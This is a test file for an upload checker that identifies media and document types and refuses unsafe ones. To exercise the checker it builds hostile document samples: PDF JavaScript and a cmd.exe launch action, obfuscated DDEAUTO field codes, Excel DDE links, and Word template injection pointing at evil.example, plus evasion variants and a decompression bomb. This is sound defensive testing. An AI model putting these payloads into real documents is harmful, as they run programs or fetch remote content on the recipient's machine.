/**
 * What uploaded files really are, and which are refused (PLAN.md 7.4). Each
 * file here is built byte by byte, as a real one is laid out.
 */
import zlib from 'zlib';
import {
  checkAudio,
  checkDocument,
  checkVideo,
  cleanGif,
  imageType,
  listZip,
  type FileCheck,
  type RangeReader,
} from '../file-checks';

const u16 = (n: number) => {
  const b = Buffer.alloc(2);
  b.writeUInt16LE(n);
  return b;
};
const be32 = (n: number) => {
  const b = Buffer.alloc(4);
  b.writeUInt32BE(n >>> 0);
  return b;
};
const text = (s: string) => Buffer.from(s, 'latin1');
const zeros = (n: number) => Buffer.alloc(n);
const message = (check: FileCheck) => (check.ok ? '' : check.message);

/** A stored file that counts how much of it is read */
const stored = (buf: Buffer): RangeReader & { bytesRead: () => number } => {
  let read = 0;
  return {
    size: buf.length,
    read: async (start, length) => {
      const part = buf.subarray(start, start + length);
      read += part.length;
      return part;
    },
    bytesRead: () => read,
  };
};

// ── Pictures ──────────────────────────────────────────────────────────

const ftyp = (brand: string, ...others: string[]) =>
  Buffer.concat([
    be32(16 + others.length * 4),
    text('ftyp'),
    text(brand),
    be32(0),
    ...others.map(text),
  ]);

describe('pictures', () => {
  it('are known by their bytes', () => {
    expect(imageType(Buffer.from([0xff, 0xd8, 0xff, 0xe0]))).toBe('jpeg');
    expect(imageType(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]))).toBe('png');
    expect(imageType(text('RIFF0000WEBP'))).toBe('webp');
    expect(imageType(text('GIF89a'))).toBe('gif');
    expect(imageType(ftyp('avif', 'mif1'))).toBe('avif');
    expect(imageType(ftyp('mif1', 'avif'))).toBe('avif');
    expect(imageType(ftyp('heic', 'mif1'))).toBe('heic');
    expect(imageType(ftyp('mif1', 'heic'))).toBe('heic');
    expect(imageType(text('<svg onload="x()">'))).toBeNull();
    expect(imageType(text('<html>'))).toBeNull();
    expect(imageType(Buffer.alloc(0))).toBeNull();
  });
});

describe('GIFs', () => {
  const block = (...data: number[]) => Buffer.from([data.length, ...data]);
  const frame = (hundredths: number) =>
    Buffer.concat([
      Buffer.from([0x21, 0xf9, 4, 0]),
      u16(hundredths),
      Buffer.from([0, 0]),
      Buffer.from([0x2c, 0, 0, 0, 0, 2, 0, 2, 0, 0, 2]),
      block(0x44, 0x01),
      Buffer.from([0]),
    ]);
  const extension = (label: number, name: string, data: string) =>
    Buffer.concat([
      Buffer.from([0x21, label]),
      ...(name ? [block(...text(name))] : []),
      block(...text(data)),
      Buffer.from([0]),
    ]);
  const gif = (...parts: Buffer[]) =>
    Buffer.concat([
      text('GIF89a'),
      u16(2),
      u16(2),
      Buffer.from([0x80, 0, 0]),
      zeros(6),
      ...parts,
      Buffer.from([0x3b]),
    ]);

  it('keep their frames, timing and looping, and lose everything else', () => {
    const clean = cleanGif(
      Buffer.concat([
        gif(
          extension(0xff, 'NETSCAPE2.0', 'abc'),
          extension(0xfe, '', 'GPS 28.5,77.3'),
          extension(0xff, 'XMP DataXMP', 'hidden location'),
          frame(10),
          frame(20)
        ),
        text('<script>added after its end</script>'),
      ])
    );
    expect(clean).toMatchObject({ width: 2, height: 2, frames: 2, durationMs: 300 });
    const kept = clean?.data.toString('latin1') ?? '';
    expect(kept).toContain('NETSCAPE2.0');
    expect(kept).not.toMatch(/GPS|hidden location|script/);
    expect(kept.endsWith(';')).toBe(true);
  });

  it('are refused when cut short or damaged', () => {
    const whole = gif(frame(10));
    expect(cleanGif(whole)).not.toBeNull();
    for (let end = 0; end < whole.length; end++) {
      expect(cleanGif(whole.subarray(0, end))).toBeNull();
    }
    expect(cleanGif(gif())).toBeNull();
    expect(cleanGif(gif(Buffer.from([0x99])))).toBeNull();
  });
});

// ── Videos and audio ──────────────────────────────────────────────────

const box = (type: string, ...parts: Buffer[]) => {
  const body = Buffer.concat(parts);
  return Buffer.concat([be32(body.length + 8), text(type), body]);
};

const track = (
  handler: 'vide' | 'soun',
  codec: string,
  size: [number, number] = [0, 0],
  turned = false
) =>
  box(
    'trak',
    box(
      'tkhd',
      zeros(40),
      // The picture's matrix: straight, or turned a quarter
      ...(turned
        ? [0, 0x10000, 0, 0xffff0000, 0, 0, 0, 0, 0x40000000]
        : [0x10000, 0, 0, 0, 0x10000, 0, 0, 0, 0x40000000]
      ).map(be32),
      be32(size[0] * 65536),
      be32(size[1] * 65536)
    ),
    box(
      'mdia',
      box('hdlr', zeros(8), text(handler), zeros(12)),
      box('minf', box('stbl', box('stsd', be32(0), be32(1), box(codec, zeros(16)))))
    )
  );

const mp4 = (tracks: Buffer[], opts: { last?: boolean; size?: number } = {}) => {
  const moov = box(
    'moov',
    box('mvhd', be32(0), zeros(8), be32(1000), be32(12_500), zeros(80)),
    ...tracks
  );
  const data = box('mdat', zeros(opts.size ?? 100));
  return Buffer.concat([ftyp('isom', 'mp42'), ...(opts.last ? [data, moov] : [moov, data])]);
};

describe('videos', () => {
  const h264 = track('vide', 'avc1', [1280, 720]);

  it('can be an H.264 MP4, with its size and length', async () => {
    expect(await checkVideo(stored(mp4([h264, track('soun', 'mp4a')])))).toEqual({
      ok: true,
      mimeType: 'video/mp4',
      ext: '.mp4',
      width: 1280,
      height: 720,
      durationMs: 12_500,
    });
  });

  it('are measured as they’re shown when filmed upright', async () => {
    const upright = mp4([track('vide', 'avc1', [1920, 1080], true)]);
    expect(await checkVideo(stored(upright))).toMatchObject({ width: 1080, height: 1920 });
  });

  it('are described without reading all of a large one, wherever its details are', async () => {
    const file = stored(mp4([h264], { last: true, size: 5_000_000 }));
    expect(await checkVideo(file)).toMatchObject({ ok: true, width: 1280 });
    expect(file.bytesRead()).toBeLessThan(100_000);
  });

  it.each([
    ['hvc1', /HEVC, which iPhones use/],
    ['hev1', /HEVC, which iPhones use/],
    ['av01', /Many phones can’t play this video/],
    ['vp09', /Many phones can’t play this video/],
  ])('are refused as %s, with how to fix it', async (codec, why) => {
    const result = message(await checkVideo(stored(mp4([track('vide', codec, [100, 100])]))));
    expect(result).toMatch(why);
    expect(result).toMatch(/H\.264/);
  });

  it('are refused when phones can’t play their sound', async () => {
    const result = await checkVideo(stored(mp4([h264, track('soun', 'ac-3')])));
    expect(message(result)).toMatch(/sound/);
  });

  it('can be a WebM, but not an MKV or an AV1', async () => {
    const webm = (inner: string) =>
      Buffer.concat([Buffer.from([0x1a, 0x45, 0xdf, 0xa3]), text(inner), zeros(50)]);
    expect(await checkVideo(stored(webm('webm V_VP9')))).toMatchObject({ mimeType: 'video/webm' });
    expect(message(await checkVideo(stored(webm('matroska V_VP9'))))).toMatch(/MKV/);
    expect(message(await checkVideo(stored(webm('webm V_AV1'))))).toMatch(/Many phones/);
  });

  it('are refused when they’re something else, damaged, or only sound', async () => {
    for (const bad of [
      text('<html><script>alert(1)</script></html>'),
      Buffer.alloc(0),
      ftyp('isom'),
      mp4([track('soun', 'mp4a')]),
      mp4([h264]).subarray(0, 120),
      Buffer.concat([ftyp('isom'), be32(4), text('moov')]),
      Buffer.concat([ftyp('isom'), be32(0xffffffff), text('moov')]),
    ]) {
      expect((await checkVideo(stored(bad))).ok).toBe(false);
    }
  });
});

describe('audio', () => {
  const mp3Frame = Buffer.from([0xff, 0xfb, 0x90, 0x64]);

  it('can be an MP3, with or without tags', async () => {
    const id3 = (size: number) =>
      Buffer.from([0x49, 0x44, 0x33, 4, 0, 0, 0, 0, (size >> 7) & 0x7f, size & 0x7f]);
    const expected = { ok: true, mimeType: 'audio/mpeg', ext: '.mp3' };
    expect(await checkAudio(stored(Buffer.concat([mp3Frame, zeros(500)])))).toEqual(expected);
    expect(
      await checkAudio(stored(Buffer.concat([id3(9_000), zeros(9_000), zeros(8), mp3Frame])))
    ).toEqual(expected);
  });

  it('can be an M4A with a cover picture, but not a video', async () => {
    expect(
      await checkAudio(stored(mp4([track('soun', 'mp4a'), track('vide', 'jpeg')])))
    ).toMatchObject({ ok: true, mimeType: 'audio/mp4', durationMs: 12_500 });
    const video = mp4([track('soun', 'mp4a'), track('vide', 'avc1')]);
    expect(message(await checkAudio(stored(video)))).toMatch(/This is a video/);
  });

  it('is refused when it’s anything else', async () => {
    for (const bad of [
      text('OggS0000'),
      text('RIFF0000WAVE'),
      text('#!/bin/sh'),
      Buffer.from([0xff, 0xfe, 0x41, 0x00]),
      Buffer.alloc(0),
    ]) {
      expect((await checkAudio(stored(bad))).ok).toBe(false);
    }
  });
});

// ── Documents ─────────────────────────────────────────────────────────

const pdf = (...parts: Array<string | Buffer>) =>
  Buffer.concat([
    text('%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n'),
    text('3 0 obj\n<< /Type /Page /Parent 2 0 R >>\nendobj\n4 0 obj\n<< /Type/Page >>\nendobj\n'),
    ...parts.map((p) => (typeof p === 'string' ? text(p) : p)),
    text('\ntrailer\n<< /Root 1 0 R >>\n%%EOF'),
  ]);

const pdfStream = (about: string, data: Buffer, length = data.length) =>
  Buffer.concat([
    text(`\n9 0 obj\n<< ${about} /Length ${length} >>\nstream\n`),
    data,
    text('\nendstream\nendobj\n'),
  ]);

const hidden = (inner: string) =>
  pdfStream('/Type /ObjStm /Filter /FlateDecode', zlib.deflateSync(text(inner)));

describe('PDFs', () => {
  it('that are ordinary are accepted, with their pages counted', async () => {
    expect(await checkDocument(pdf(), '.pdf')).toEqual({
      ok: true,
      mimeType: 'application/pdf',
      ext: '.pdf',
      pages: 2,
    });
    const newer = pdf(hidden('<< /Type /Page >> << /Type /Page >> << /Type /Pages >>'));
    expect(await checkDocument(newer, '.pdf')).toMatchObject({ ok: true, pages: 4 });
  });

  it.each([
    ['a script', '5 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj'],
    ['a script spelt with codes', '5 0 obj << /S /J#61vaScript >> endobj'],
    ['a scripted form', '5 0 obj << /AcroForm << /XFA 6 0 R >> >> endobj'],
  ])('with %s are refused', async (_what, part) => {
    expect(message(await checkDocument(pdf(part), '.pdf'))).toMatch(/scripts/);
  });

  it('with a script hidden in a compressed part are refused', async () => {
    const result = await checkDocument(pdf(hidden('<< /S /JavaScript /JS 8 0 R >>')), '.pdf');
    expect(message(result)).toMatch(/scripts/);
  });

  it('can’t hide one behind a false end', async () => {
    const packed = zlib.deflateSync(text('<< /S /JavaScript /JS 8 0 R >>'), { level: 0 });
    // The data itself says "endstream" before the script; the length says otherwise
    const inner = zlib.deflateSync(text('x endstream y << /S /JavaScript >>'), { level: 0 });
    for (const data of [packed, inner]) {
      const file = pdf(pdfStream('/Type /ObjStm /Filter /FlateDecode', data));
      expect(message(await checkDocument(file, '.pdf'))).toMatch(/scripts/);
    }
  });

  it('that open other programs, hold other files, or have a password are refused', async () => {
    const check = async (part: string) => message(await checkDocument(pdf(part), '.pdf'));
    expect(await check('5 0 obj << /S /Launch /F (cmd.exe) >> endobj')).toMatch(/other programs/);
    expect(await check('5 0 obj << /Names << /EmbeddedFiles 6 0 R >> >> endobj')).toMatch(
      /other files/
    );
    expect(await check('trailer << /Encrypt 7 0 R >>')).toMatch(/password/);
  });

  it('that can’t be checked are refused, including ones that open to a huge size', async () => {
    const broken = pdf(pdfStream('/Type /ObjStm', Buffer.from('not compressed')));
    expect(message(await checkDocument(broken, '.pdf'))).toMatch(/couldn’t be checked/);
    const bomb = pdf(pdfStream('/Type /ObjStm', zlib.deflateSync(Buffer.alloc(25 * 1024 * 1024))));
    expect(message(await checkDocument(bomb, '.pdf'))).toMatch(/couldn’t be checked/);
  });

  it('aren’t refused for letters that happen to be in a picture or font', async () => {
    const file = pdf(pdfStream('/Subtype /Image', text('..../JS ..../Launch ..../JavaScript')));
    expect((await checkDocument(file, '.pdf')).ok).toBe(true);
  });
});

type Parts = Record<string, string | Buffer>;
const zip = (files: Parts, opts: { flags?: number; size?: number } = {}) => {
  const local: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  for (const [name, body] of Object.entries(files)) {
    const data = typeof body === 'string' ? text(body) : body;
    const packed = zlib.deflateRawSync(data);
    const size = opts.size ?? data.length;
    const about = Buffer.concat([
      u16(opts.flags ?? 0),
      u16(8),
      zeros(8),
      Buffer.from(new Uint32Array([packed.length, size]).buffer),
      u16(name.length),
      u16(0),
    ]);
    const entry = Buffer.concat([text('PK\x03\x04'), u16(20), about, text(name), packed]);
    central.push(
      Buffer.concat([
        text('PK\x01\x02'),
        u16(20),
        u16(20),
        about,
        zeros(10),
        Buffer.from(new Uint32Array([offset]).buffer),
        text(name),
      ])
    );
    local.push(entry);
    offset += entry.length;
  }
  const list = Buffer.concat(central);
  return Buffer.concat([
    ...local,
    list,
    text('PK\x05\x06'),
    zeros(4),
    u16(central.length),
    u16(central.length),
    Buffer.from(new Uint32Array([list.length, offset]).buffer),
    u16(0),
  ]);
};

const TYPES = '<Types><Override ContentType="application/xml"/></Types>';
const docx = (more: Parts = {}, opts = {}) =>
  zip({ '[Content_Types].xml': TYPES, 'word/document.xml': '<w:document/>', ...more }, opts);

describe('Word, Excel and PowerPoint files', () => {
  it('that are ordinary are accepted', async () => {
    expect(listZip(docx())?.map((i) => i.name)).toEqual([
      '[Content_Types].xml',
      'word/document.xml',
    ]);
    expect(await checkDocument(docx(), '.docx')).toMatchObject({ ok: true, ext: '.docx' });
    const links =
      '<Relationship Type="x/hyperlink" TargetMode="External" Target="https://abc.in"/>';
    expect((await checkDocument(docx({ 'word/_rels/document.xml.rels': links }), '.docx')).ok).toBe(
      true
    );
  });

  it('with macros are refused, whatever they’re called', async () => {
    for (const file of [
      docx({ 'word/vbaProject.bin': 'x' }),
      docx({ 'xl/macrosheets/sheet1.xml': 'x' }),
      docx({ 'word/activeX/activeX1.xml': 'x' }),
      docx({ '[Content_Types].xml': '<Types ContentType="word.document.macroEnabled.main"/>' }),
    ]) {
      expect(message(await checkDocument(file, '.docx'))).toMatch(/macros/);
    }
  });

  it('that load something from elsewhere when opened are refused', async () => {
    const template =
      '<Relationships><Relationship Id="1" Type="http://x/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>';
    const file = docx({ 'word/_rels/settings.xml.rels': template });
    expect(message(await checkDocument(file, '.docx'))).toMatch(/another place/);
  });

  it('can’t hide that in UTF-16, letters written as codes, or a different prefix', async () => {
    const relation = (mode: string, tag = 'Relationship') =>
      `<Relationships><${tag}\n Type="http://x/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="${mode}"/></Relationships>`;
    const wide = Buffer.from(`\ufeff${relation('External')}`, 'utf16le');
    for (const hidden of [
      wide,
      Buffer.from(wide).swap16(),
      wide.subarray(2),
      relation('Extern&#97;l'),
      relation('Extern&#x61;l'),
      relation('External', 'r:Relationship'),
    ]) {
      const file = docx({ 'word/_rels/settings.xml.rels': hidden });
      expect(message(await checkDocument(file, '.docx'))).toMatch(/another place/);
    }
    const types = Buffer.from('<Types ContentType="word.document.macroEnabled.main"/>', 'utf16le');
    expect(message(await checkDocument(docx({ '[Content_Types].xml': types }), '.docx'))).toMatch(
      /macros/
    );
  });

  it('that have another file inside are refused, but a chart can keep its data', async () => {
    for (const name of [
      'word/embeddings/oleObject1.bin',
      'xl/embeddings/Microsoft_Excel_Sheet1.xlsm',
      'word/embeddings/setup.exe',
    ]) {
      expect(message(await checkDocument(docx({ [name]: 'x' }), '.docx'))).toMatch(/inside it/);
    }
    const chart = docx({
      'word/embeddings/': '',
      'word/embeddings/Microsoft_Excel_Sheet1.xlsx': 'x',
    });
    expect((await checkDocument(chart, '.docx')).ok).toBe(true);
  });

  it('that start a program or load data when opened are refused', async () => {
    const field = (...pieces: string[]) => ({
      'word/document.xml': pieces
        .map((p) => `<w:r><w:instrText xml:space="preserve">${p}</w:instrText></w:r>`)
        .join(''),
    });
    const simple = (instr: string) => ({ 'word/footer1.xml': `<w:fldSimple ${instr}/>` });
    const sheet = (files: Parts) =>
      zip({ '[Content_Types].xml': '<Types/>', 'xl/workbook.xml': '<workbook/>', ...files });
    const unsafe: Array<[file: Buffer, ext: string]> = [
      [docx(field('DDEAUTO cmd "/k"')), '.docx'],
      [docx(field(' PAGE ', ' DD', 'EAUTO "cmd"')), '.docx'],
      [docx(field('DD<!-- hidden -->EAUTO "cmd"')), '.docx'],
      [docx(field('D<?x y?>DE "cmd"')), '.docx'],
      [docx(field('<![CDATA[DDEAUTO "cmd"]]>')), '.docx'],
      [docx(field('&#68;DE &quot;cmd&quot;')), '.docx'],
      [docx(simple('w:instr=" dde cmd /k "')), '.docx'],
      [docx(simple("w:instr=' DDEAUTO cmd '")), '.docx'],
      [docx(simple('w:instr="&quot;x&quot; DDE cmd"')), '.docx'],
      [docx({ 'word/document.xml': Buffer.from('<x:instrText>DDE a', 'utf16le') }), '.docx'],
      [sheet({ 'xl/connections.xml': '<connections/>' }), '.xlsx'],
      [sheet({ 'xl/externalLinks/externalLink1.xml': '<x:ddeLink ddeService="cmd"/>' }), '.xlsx'],
      [sheet({ 'xl/externalLinks/externalLink1.xml': '<oleLink progId="Package"/>' }), '.xlsx'],
    ];
    for (const [file, ext] of unsafe) {
      expect(message(await checkDocument(file, ext))).toMatch(/starts another program/);
    }
    const ordinary: Array<[file: Buffer, ext: string]> = [
      [docx(field('PAGE', 'HYPERLINK "https://abc.in"', 'ADDRESSBLOCK', 'DATE')), '.docx'],
      [docx({ 'word/document.xml': '<w:t>We use DDE links at work</w:t>' }), '.docx'],
      [
        sheet({
          'xl/externalLinks/externalLink1.xml': '<externalBook><sheetNames/></externalBook>',
        }),
        '.xlsx',
      ],
    ];
    for (const [file, ext] of ordinary) expect((await checkDocument(file, ext)).ok).toBe(true);
  });

  it('that open to more than they say are refused, however many parts they have', async () => {
    const hidden = zip(
      { '[Content_Types].xml': '<Types/>', 'word/document.xml': 'x'.repeat(100_000) },
      { size: 10 }
    );
    expect(message(await checkDocument(hidden, '.docx'))).toMatch(/damaged/);
    const large = docx({}, { size: 40 * 1024 * 1024 });
    expect(message(await checkDocument(large, '.docx'))).toMatch(/damaged|too large/);
  });

  it('with a password, in an older format, damaged, or far too large are refused', async () => {
    const check = async (file: Buffer, ext = '.docx') => message(await checkDocument(file, ext));
    expect(await check(docx({}, { flags: 1 }))).toMatch(/password/);
    const old = Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]);
    expect(await check(old)).toMatch(/older Office format/);
    expect(await check(docx(), '.xlsx')).toMatch(/damaged/);
    expect(await check(zip({ 'a.txt': 'x' }))).toMatch(/damaged/);
    expect(await check(docx().subarray(0, 60))).toMatch(/damaged/);
    expect(await check(docx({}, { size: 200 * 1024 * 1024 }))).toMatch(/too large/);
  });
});

describe('text files', () => {
  it('can be in any script, and aren’t web pages or programs', async () => {
    const check = (data: Buffer, ext: string) => checkDocument(data, ext);
    expect(await check(Buffer.from('नाम, शहर\nरवि, नोएडा'), '.csv')).toMatchObject({
      ok: true,
      mimeType: 'text/csv',
    });
    expect((await check(Buffer.from('Plain text'), '.txt')).ok).toBe(true);
    expect(message(await check(text('<html><body>'), '.txt'))).toMatch(/web page/);
    expect(message(await check(Buffer.from([0x4d, 0x5a, 0, 0, 3]), '.txt'))).toMatch(
      /isn’t a text file/
    );
    expect(message(await check(Buffer.alloc(0), '.txt'))).toMatch(/empty/);
    expect(message(await check(text('x'), '.exe'))).toMatch(/Add a PDF/);
  });
});
